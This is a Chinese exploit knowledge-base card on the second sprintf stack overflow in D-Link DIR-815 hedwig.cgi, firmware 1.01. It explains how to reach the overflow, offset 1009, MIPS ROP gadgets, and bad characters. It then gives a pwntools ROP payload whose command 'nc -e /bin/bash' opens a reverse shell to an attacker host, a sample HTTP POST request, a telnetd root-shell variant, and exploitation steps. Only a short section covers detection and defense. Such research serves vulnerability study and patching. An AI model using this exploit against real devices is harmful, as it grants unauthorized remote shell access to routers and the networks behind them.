---
id: binary-pwn-stack-dir815-hedwig-second-sprintf-post-uid-vartmp-rop
title: DIR-815 hedwig.cgi 第二处 sprintf 溢出：POST 体须含 uid= 且 /var/tmp 存在，偏移 1009 的 MIPS ROP getshell
type: scenario
domain: binary
path: binary/pwn/stack
technique: mips-cgi-second-sprintf-reachability-rop
tags:
- binary
- pwn
- mips
- iot
- dlink
- dir-815
- stack-overflow
- rop
- cgi
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-11-22'
affected_versions: DIR-815 固件 1.01（原文标注）
verification:
  verified_by: verifier-V1009
  verified_at: '2026-11-22T22:46:19+08:00'
  notes: 已对照原文全文与图06/13/14/22/41/42核对：两处 sprintf、POST 体含 uid= 使 sobj_strdup 产生非空 haystack、/var/tmp 与 fopen(w) 清空 temp.xml 的可达性、qemu-system 下 ra=0x68423668 与偏移1009、system 0x53200 低字节00用 system-1+0x45988、gadget 0x159cc、libc基址0x77f34000、sleep/shellcode变体与坏字符均与原文一致；图42证实 nc 反弹shell。affected_versions 原文明确1.01，保留。未验证点：未复现固件/exp；dedup 与第一处 sprintf 卡 binary-pwn-stack-mips-hedwig-cgi-uid-rop 为同漏洞不同溢出点，按 dedup_review 独立保留。2026-12-09 依另一复现卡 dir815-hedwig-cookie-uid-second-sprintf-delay-slot-rop 的截图证据补充边界：该复现在 qemu 用户模式下任意非空 POST 体即可触发第二处溢出，与本卡「必须含 uid=」「user 模式不可达」不一致，已在卡内互链注明以目标实测为准。
url: /docs/binary/pwn/stack/binary-pwn-stack-dir815-hedwig-second-sprintf-post-uid-vartmp-rop/
draft: false
kb_aliases:
- DIR-815 第二处 sprintf
- hedwig.cgi 偏移 1009
- /var/tmp temp.xml
- sess_get_uid 栈溢出
- DIR-815_FIRMWARE_1.01
---

## 一句话结论

DIR-815 的 `hedwig.cgi`（`cgibin` 符号链接）在 `hedwigcgi_main` 中有两处 `sprintf` 栈溢出；第二处（`/htdocs/webinc/fatlady.php\nprefix=%s/%s`）只有在 POST 请求体含 `uid=...`（使 `sobj_strdup` 分配出非空 haystack）且文件系统存在 `/var/tmp` 目录时才可达——qemu 用户模式下 `fopen(...,'w')` 会把临时 XML 清空，响应固定为 `no xml data` 而永远到不了第二处；改用 qemu-system 仿真或真机后，第二处溢出对保存 `ra` 的偏移为 1009，用 libuClibc gadget 构造 MIPS ROP（`system-1` + `addiu` 还原，或 `sleep(1)` 清 cache 后跳 shellcode）即可 getshell。

## 原理

- **两处 sprintf**：`hedwigcgi_main` 先从 `HTTP_COOKIE` 的 `uid=` 后取值，第一处 `sprintf(vuln_s, "%s/%s/postxml", "/runtime/session", uid)` 写入固定栈缓冲区且不限长；继续执行还会进入第二处 `sprintf(..., "/htdocs/webinc/fatlady.php\nprefix=%s/%s", ...)`，同样拼入 uid，可覆盖第一处留在栈上的内容。只要到达第二处，溢出偏移与 ROP 布局都与第一处不同。
- **POST 体必须含 uid=**：漏洞代码在取 uid 后会调用 `sobj_strdup` 申请堆空间并把指针存到 `haystack`；若 POST 数据中没有 `uid=...`，该申请不会发生，`haystack` 为 0，随后 `lw $v0, haystack; bnez $v0, loc_4096F0` 不跳转，直接走到 `no xml data.` 分支（`loc_409A64`），第二处 sprintf 被跳过。因此利用时必须构造 `REQUEST_METHOD=POST` 且请求体含 `uid=任意值`。
- **/var/tmp 目录门槛**：第二处之前会打开 `/var/tmp/temp.xml`；目录不存在时返回 `unable to open temp file`。手工创建 `/var/tmp` 后仍返回 `no xml data`，原因是打开方式为 `'w'`——同名文件已存在时会被清空，读到的永远是空 XML；在 qemu 用户模式下因此无法继续到第二处 sprintf（这是很多复现停在第一处的原因）。
- **系统模式/真机可达**：在 qemu-system-mipsel 启动的完整 Debian mipsel 系统（scp 固件文件系统、按 `httpcfg.php` 改写 conf 启动 `/sbin/httpd`）或真实 DIR-815 上，流程能走到第二处 sprintf；用 cyclic 模式触发后 `ra=0x68423668`，`patternLocOffset.py -s 0x68423668` 得到偏移 1009。
- **MIPS ROP**：关闭 ASLR 后 libc（`libuClibc-0.9.30.1.so`）基址固定（qemu-system 实测 0x77f34000）。`system` 偏移 0x53200 的最低位是 `\x00`，会在 `sess_get_uid`/`sprintf` 处理字符串时被截断，因此写 `system-1`（0x531ff）再用 `addiu $s0, $s0, 1` gadget（0x45988）加回；gadget `0x159cc` 把 `$s5=$sp+0x10` 处的命令地址传入 `$a0` 并跳 `$s0`（system）。payload 布局为 0x3cd（973）填充 + 9 个保存寄存器槽（s0–s7/fp）+ ra，ra 正好位于偏移 1009，命令串放在 sp+0x10。
- **sleep+shellcode 变体**：也可用 `li $a0,1`（0x57E50）→ `mipsrop.tail()`（0x3B8A8）→ sleep（0x56BD0）→ `stackfinder`（0x14F28）→ `move $t9,$s1`（0x1DD08）跳到栈上 shellcode（execve 或反弹 shell）；先 sleep(1) 是为了让 MIPS 分离的 I/D cache 同步（cache incoherency）。注意 qemu 用户模式下 `system()` 内部 fork 会失败、`$fp` 为空导致 `lw $v0,0x180($fp)` 崩溃，system 链需在 qemu-system/真机验证。
- **坏字符**：构造 payload 时避开 `0x00`、`0x20`（空格）、`0x3a`（:）、`0x3f`（?）、`0x3b`（;）、`0x0a`（\n）等会被 Cookie/sprintf 处理截断的字节；例如 gadget 0xBB44 因地址含 0x3b 不可用。

## 触发条件

- DIR-815 固件 1.01（原文；同类 cgibin 也可能受影响），`/hedwig.cgi` 可未认证访问。
- HTTP 请求方法为 POST，Cookie 含 `uid=` 且长度可控，POST 体同时包含 `uid=...` 字段。
- 目标文件系统存在 `/var/tmp`（或可创建），并能让流程走到第二处 sprintf。
- 二进制无 canary/NX/PIE 且 ASLR 已关闭/地址可预测；有 libuClibc gadget 与 system/sleep 符号。
- HTTP 服务由真实固件、qemu-system 仿真或 Firmadyne 启动。

## 利用步骤

1. binwalk 解包固件，确认 `hedwig.cgi` 指向 `cgibin`；IDA/Ghidra 定位 `hedwigcgi_main`、`sess_get_uid` 与两处 `sprintf`。
2. qemu 用户模式验证：无 `/var/tmp` 返回 `unable to open temp file`；创建后仍 `no xml data`（fopen 'w' 清空）；在 test.sh 中把 `echo "uid=xxx"` 加入输入流并确保 POST 体含 `uid=`，才能越过 haystack 判空分支。
3. 使用 qemu-system-mipsel（Debian mipsel 镜像）按 `httpcfg.php` 生成 conf 启动 httpd；关闭 ASLR（`echo 0 > /proc/sys/kernel/randomize_va_space`），用 gdbserver + gdb-multiarch 在 `hedwigcgi_main` 返回处断点，pattern 触发得到 ra=0x68423668，算出偏移 1009（第二处 sprintf）。
4. 确定 libc 基址（`/proc/<pid>/maps` 或 vmmap）与 gadget：`system-1` + 0x45988（addiu $s0,1）+ 0x159cc（stackfinder/传 a0）；或 sleep+shellcode 四条 gadget。
5. 构造 payload（0x3cd 填充 + 寄存器 + ra + 命令），通过 HTTP POST `/hedwig.cgi` 发送 Cookie `uid=<payload>` 与 body `uid=1234`。
6. 攻击机 `nc -lvp 9999` 接收 shell；Firmadyne 环境可换 libc 基址 0x2aaf8000 执行 `telnetd -p 222 -l /bin/sh`；实体机刷 1.01 后同样可用 system exp 拿 shell。

## PoC

MIPS ROP（qemu-system，libc 基址 0x77f34000）：

```python
from pwn import *
context.endian = "little"; context.arch = "mips"
base = 0x77f34000
system_addr_1 = 0x53200 - 1
gadget1 = 0x45988   # addiu $s0,$s0,1; ... jalr $t9
gadget2 = 0x159cc   # addiu $s5,$sp,0x10; ... move $a0,$s5; jalr $s0
cmd = "nc -e /bin/bash 192.168.79.145 9999"

padding  = b"A" * 973                    # 0x3cd；ra 位于偏移 1009
padding += p32(base + system_addr_1)     # s0 = system-1
padding += p32(base + gadget2)           # s1
padding += b"A" * 4 * 4                  # s2-s5
padding += b"A" * 4 * 3                  # s6/s7/fp
padding += p32(base + gadget1)           # ra
padding += b"B" * 0x10
padding += cmd.encode()
```

```http
POST /hedwig.cgi HTTP/1.1
Host: 192.168.79.143:1234
Cookie: uid=<上述 payload>
Content-Type: application/x-www-form-urlencoded
Content-Length: 100

uid=1234
```

```text
# 返回后攻击机 nc 收到来自 192.168.79.143 的连接，ls 可执行（原文图 42）
```

## 变体与关联

- 变体：第二处 sprintf 也可用 sleep+shellcode 链（0x57E50/0x3B8A8/0x14F28/0x1DD08 + 反弹 shell shellcode），先 sleep(1) 解决 MIPS I/D cache 不一致。
- 变体：Firmadyne 环境 libc 基址通常为 0x2aaf8000（metasploit 模块同样记录），命令换 `telnetd -p 222 -l /bin/sh` 或在实体机直接 system 执行。
- 同漏洞另一溢出点：[[binary-pwn-stack-mips-hedwig-cgi-uid-rop]]（第一处 `%s/%s/postxml` sprintf 的偏移与 system-1 ROP；本卡聚焦第二处 sprintf 的可达条件与偏移 1009）。
- 同技术：[[binary-pwn-rop-mips32-shellcode-cache-coherence-sleep]]（sleep(1) 同步 cache、qemu-user 下 system() fork 失败导致 $fp 空指针的坑）。
- 关联：[[code-analysis-reverse-firmware-qemu-system-mipsel-router-httpd]]（qemu-system 启动路由器 httpd 的仿真环境）。
- 同漏洞另一复现：[[dir815-hedwig-cookie-uid-second-sprintf-delay-slot-rop]]（DIR-815 A1 固件 1.01，另一篇文章的复现）。该复现的截图显示 qemu 用户模式下用任意非空 POST 体即可走到第二处溢出并拿到 shell，与本卡「POST 体必须含 uid=」「qemu user 模式不可达」的描述存在出入——可能源于固件/仿真环境或请求构造差异，实战以目标实测行为为准。
- 边界：不同固件版本/编译选项的缓冲区大小、偏移、libc 基址与 gadget 都会变化；未关闭 ASLR 或 NUL 截断会导致链失败。

## 检测与防御

- 防御：把 `sprintf` 改为 `snprintf` 并限制 `uid` 长度；对 Cookie/uid 做字符与长度白名单；不要在 CGI 中直接拼接用户输入到栈缓冲。
- 防御：编译期开启 canary、NX、PIE、Full RELRO 与 ASLR；移除可执行栈；限制 `/var/tmp` 等临时目录的可写与可创建性。
- 检测：`/hedwig.cgi` 收到超长 `uid` Cookie 或异常 POST 体；CGI 进程崩溃/异常返回；设备上出现 `nc`/`telnetd` 子进程或非常驻监听端口。
- 检测：固件仿真/真机测试时监控 `hedwigcgi_main` 附近的栈破坏；对路由器管理面做固件版本核查（1.01 受影响）。
